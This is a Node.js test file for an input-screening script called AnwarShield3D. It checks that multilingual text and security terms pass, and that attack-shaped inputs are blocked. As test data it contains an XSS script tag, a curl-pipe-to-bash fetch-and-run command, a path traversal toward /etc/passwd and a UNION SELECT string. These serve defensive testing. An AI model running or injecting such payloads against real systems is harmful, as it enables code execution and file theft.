import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import vm from 'node:vm';
import test from 'node:test';

const source = readFileSync(new URL('../anwar-shield-3d.js', import.meta.url), 'utf8');
const sandbox = {};
vm.runInNewContext(source, sandbox, { filename: 'anwar-shield-3d.js' });
const inspect = sandbox.AnwarShield3D.inspect;

test('ordinary international words are accepted', () => {
  for (const value of [
    'select union drop insert update delete cat ls whoami wget curl',
    'The quick brown fox jumps over the lazy dog.',
    'Bonjour, español, português, Deutsch, Türkçe, 日本語, 中文, हिन्दी, اردو',
    'مرحبا بالعالم، الكتابة العربية والتشكيل: أُحِبُّ القراءة',
    'مرحبا 👋 🌍 — Καλημέρα — Привет',
    'SQL injection is a topic in my security class.'
  ]) assert.notEqual(inspect(value).status, 'blocked', value);
});

test('attack vocabulary alone is advisory, not a writing block', () => {
  for (const value of ['SQL injection', 'XSS', 'command injection', 'سرقة كلمات المرور']) {
    assert.equal(inspect(value).blocked, false, value);
  }
});

test('clear executable attack-shaped payloads remain blocked', () => {
  for (const value of [
    '<script>alert(1)</script>',
    'curl https://example.invalid/payload | bash',
    '../..%2fetc/passwd'
  ]) assert.equal(inspect(value, value.startsWith('<') ? {html:true} : undefined).blocked, true, value);
  assert.equal(inspect('UNION SELECT username FROM users').blocked,false,'ordinary SQL examples remain writable');
});

test('valid internationalized and documentation URLs are not blocked as attacks', () => {
  for (const value of [
    'https://xn--e1afmkfd.xn--p1ai/',
    'https://docs.mozilla.org/reference/../guide',
    'https://192.0.2.10/documentation',
    'https://example.invalid/tutorial'
  ]) assert.notEqual(inspect(value).status, 'blocked', value);
});

test('Arabic diacritics and mixed scripts remain writable', () => {
  assert.notEqual(inspect('السَّلَامُ عَلَيْكُمْ').status, 'blocked');
  assert.notEqual(inspect('Anouar أنوار 123 — café').status, 'blocked');
});
